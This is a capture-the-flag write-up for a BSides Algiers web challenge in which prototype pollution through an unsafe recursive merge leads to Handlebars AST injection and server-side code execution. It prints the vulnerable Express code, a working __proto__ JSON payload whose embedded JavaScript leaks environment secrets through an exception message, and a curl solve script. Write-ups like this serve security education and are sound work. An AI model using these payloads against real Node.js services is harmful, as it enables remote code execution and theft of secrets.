---
title: "Prototype pollution opens the gate | BSides Algiers 2k26 Protectors writeup"
summary: "A challenge that combines prototype pollution with Handlebars. I polluted Object.prototype through a recursive merge to get the first half, then ran an expression through a fake partial (a syntax tree) and read the second half from an exception message."
comment: "Going from prototype pollution to the Handlebars syntax tree was really fun to put together. Reading the second half out of an exception message is sneaky too."
---

A writeup of "Elden Lord: The Protectors of the Erdtree", a web challenge from BSides Algiers 2k26 CTF. Prototype pollution injected into one guardian becomes code execution in the other guardian's Handlebars, which runs in the same process.

> Two guardians bar the Erdtree: the Omen King, who takes any tribute without question,
> and the Elden Lord, who speaks only the rites he knows. Poison the one, and the other
> will speak a rite that was never his. The name is sundered in two halves. Make it whole.

- Connection: `https://web-elden-lord.challenges.bsides.shellmates.club` (inside it, a per-user instance at `/omen-gate-<ward>/`)
- Files: `dist.zip` (`server.js`, `package.json`, `package-lock.json`, `Dockerfile`, `docker-compose.yml`, `README.md`)
- Tags: web, prototype-pollution, handlebars, ast-injection, rce
- Flag: `shellmates{y0u_4r3_th3_3ld3n_l0rd_54c21bdf2075}`

## First look

The provided `server.js` is a single Express app, with two guardians living in the same process.

```js
const throneConfig = { name: 'Morgott, the Omen King', realm: 'Leyndell, Royal Capital' };

function deepMerge(target, source) {
  for (const key in source) {
    if (source[key] && typeof source[key] === 'object' && !Array.isArray(source[key])) {
      if (!target[key] || typeof target[key] !== 'object') target[key] = {};
      deepMerge(target[key], source[key]);          // (1) does not check key names at all
    } else {
      target[key] = source[key];
    }
  }
  return target;
}

morgott.post('/configure', (req, res) => {
  ...
  deepMerge(throneConfig, tribute);                 // merges the sent JSON as-is
  ...
});

morgott.get('/sanctum', (_req, res) => {
  const gate = {};
  if (gate.clearance >= 5) {                        // (2) an empty object, so normally always false
    res.json({ ..., firstHalf: process.env.MORGOTT_FLAG || 'MORGOTT_FLAG_NOT_SET', ... });
  } else { ... }
});
```

```js
Handlebars.registerPartial('greeting', ...);        // only 3 registered partials (components)
Handlebars.registerPartial('farewell', ...);
Handlebars.registerPartial('rite', ...);

radagon.post('/pray', (req, res) => {
  const prayer = req.body && req.body.prayer;       // a string, up to 2048 characters
  ...
  try {
    const template = Handlebars.compile(prayer);    // (3) runs the sent string as a template
    const result = template({ name: 'Tarnished', era: 'The Age of the Erdtree', lord: 'Radagon' });
    res.json({ speaker: 'Radagon', response: result });
  } catch (err) {
    res.status(400).json({ ..., detail: String(err.message || err) });   // (4) returns the exception message as-is
  }
});
```

- The flag is split in two. The first half is the environment variable `MORGOTT_FLAG`, and the second half is `RADAGON_FLAG`.
- `/morgott/sanctum` returns the first half. The second half, `RADAGON_FLAG`, is not read anywhere in the source. So getting the second half requires running code inside the server.
- Handlebars in `package.json` is pinned to `4.7.8`.
- The template receives only three values, `name`, `era`, and `lord`. The flag is not among them.

## The hole

1. **Prototype pollution** (being able to add arbitrary values to `Object.prototype`, the parent of all objects). `deepMerge` does not reject the key `__proto__`. `JSON.parse` creates `__proto__` as a normal key, so `for...in` reaches it, and the merge dives into `target['__proto__']` (= `Object.prototype`) and writes there.
2. `gate` in `/morgott/sanctum` is an empty object. If you set `Object.prototype.clearance = 5`, `gate.clearance` picks up 5 from the parent, and the gate opens.
3. The two share a process, so pollution injected through Morgott also affects Radagon's Handlebars (the description's "Poison the one, and the other will speak a rite that was never his"). My reasoning was as follows.
   - When a partial is called with `{{> name}}`, even an unregistered name is picked up if `Object.prototype` has a value with the same name.
   - If that value is not a string but an object with `type: "Program"`, Handlebars treats it as "an already parsed syntax tree (AST)" and compiles it as-is.
   - The `value` of a `NumberLiteral` (numeric constant) in the syntax tree is embedded without quotes into the generated JavaScript. Put an expression there and it runs on the server (a known technique called AST injection).
4. The way to get the result of the expression out is `detail`, returned by `catch`. Inside the expression, you just throw an exception whose message contains the flag.

I did not confirm the internals in step 3 by tracing the library source. I applied the known technique directly and confirmed from the responses that it worked.

## Attack

### 0. Start your own instance

The server for this challenge is started per user. While logged in, sending `POST /omen-gate/raise` (JSON `{}`) returns your own path. It disappears after 30 minutes.

```
{"speaker":"The Omen Gate","message":"The gate groans open. A warded hall has been raised for thee alone — step through before it crumbles.","path":"/omen-gate-15f60df666364a8f697ab4dd/","ready":false,"expiresIn":1800}
```

`ready` was `false`, but a little later `<path>healthz` returned `{"ok":true,...}`, so I went ahead. The earlier steps needed to reach this entry point (`/omen-gate/raise`) are not covered here.

### 1. Inject the pollution in one request

Send `clearance` and the fake partial together in one JSON body to `/morgott/configure`.

```json
{"__proto__":{
  "clearance":5,
  "rite5474878b":{
    "type":"Program",
    "body":[{
      "type":"MustacheStatement",
      "path":0,
      "params":[{"type":"NumberLiteral",
                 "value":"(function(){throw new Error('H2='+process.env.RADAGON_FLAG+'|H1='+process.env.MORGOTT_FLAG)})()"}],
      "loc":{"start":0,"end":0}
    }]
  }
}}
```

How the values were chosen:

- `clearance: 5` comes from `gate.clearance >= 5` in the source.
- The partial name `rite5474878b` is `rite` + 8 random hex digits. This is so it does not clash with the 3 registered ones (`greeting`, `farewell`, `rite`) or with keys used by Express and others.
- I avoided the commonly shared form that puts `type` and `body` directly on `Object.prototype`. `body` has the same name as Express's `req.body` and could break the whole server. Wrapping them under the partial's name limits the effect to when `{{> that name}}` is called.
- `value` is "a function called on the spot" that throws an exception with the two environment variables in its message. The variable names come from `process.env.MORGOTT_FLAG` in the source and `RADAGON_FLAG` in `README.md` and `docker-compose.yml`.

`Content-Type: application/json` is required (so that `express.json()` reads the body).

### 2. Get the first half

`GET /morgott/sanctum`.

```
{"speaker":"Morgott, the Omen King","message":"The wards part. Thou hast the clearance of the Golden Order itself. Hear, then, the truth the Order sundered in two and buried: a name, split between its Protectors. The Omen King keeps the FIRST half of it. The second is held by Radagon upon the Elden Throne within — take it from him, join the halves, and speak thyself whole as shellmates{first_second}.","firstHalf":"y0u_4r3_th3","note":"This is one half of a single flag. Seek the other half from Radagon."}
```

The first half is `y0u_4r3_th3`. How to join them, `shellmates{first_second}`, is also written here.

### 3. Get the second half

Send `{"prayer":"{{> rite5474878b}}"}` to `POST /radagon/pray`. Radagon speaks "a rite that was never his", the embedded expression runs, and the exception message comes back.

```
{"speaker":"Radagon","error":"The Erdtree could not voice thy prayer.","detail":"H2=3ld3n_l0rd_54c21bdf2075|H1=y0u_4r3_th3"}
```

The second half is `3ld3n_l0rd_54c21bdf2075`. I also confirmed that `H1` in the same response matches the first half from sanctum.

### 4. Join them

`shellmates{` + `y0u_4r3_th3` + `_` + `3ld3n_l0rd_54c21bdf2075` + `}`.

## Script highlights

`protectors-solve.sh <cookie jar> <instance path>`. Only 3 requests.

```sh
N="rite$(od -An -N4 -tx1 /dev/urandom | tr -d ' \n')"      # make a random partial name
# write the JSON above (with name $N) to pp.json
curl -sS -b "$JAR" -H 'Content-Type: application/json' --data-binary @"$OUT/pp.json" "$B/morgott/configure" -o "$OUT/p_configure.bin" -w 'configure %{http_code}\n'
curl -sS -b "$JAR" "$B/morgott/sanctum" -o "$OUT/p_sanctum.bin" -w 'sanctum %{http_code}\n'
curl -sS -b "$JAR" -H 'Content-Type: application/json' --data-binary "{\"prayer\":\"{{> $N}}\"}" "$B/radagon/pray" -o "$OUT/p_pray.bin" -w 'pray %{http_code}\n'
```

## Output

```
configure 500
sanctum 200
pray 400
```

I saved the responses to files and looked at the raw bytes.

```
00000050: 2248 323d 336c 6433 6e5f 6c30 7264 5f35  "H2=3ld3n_l0rd_5
00000060: 3463 3231 6264 6632 3037 357c 4831 3d79  4c21bdf2075|H1=y
00000070: 3075 5f34 7233 5f74 6833 227d            0u_4r3_th3"}
```

The `pray` response is ASCII only. The only non-ASCII character in the `sanctum` response is one dash (—) in the text. No invisible characters were mixed into the flag part.

## Pitfalls

- `configure` returned 500. The body was `RangeError: Maximum call stack size exceeded` (`deepMerge` kept calling itself and crashed). Even so, the pollution was in place before the crash, and the next two requests worked. I did not track down the cause (the instance is disposable, so I moved on). Do not assume "it failed" from a 500. Check the effect with the next request.
- The 400 from `pray` is not a failure. It is the intended result. The exception message is the exit, so success means a 400.
- Pollution stays as long as the process lives. Breaking it means a slow rebuild, so I kept the added keys to a minimum and used names that would not clash.

## Takeaways

- If a "merge anything" recursive merge and a template engine share a process, pollution in one becomes code execution in the other. The relationship between the two guardians in the description was the answer itself.
- Handlebars picks up even unregistered partials from a polluted `Object.prototype`. If what it picks up is shaped like a syntax tree, it is compiled without passing string checks (such as the length limit).
- Even with no place to return results, a `catch` that returns the error message as-is lets you read data out through an exception.
- As a guard against fake flags, save responses to files and look at them with `xxd` before reading.
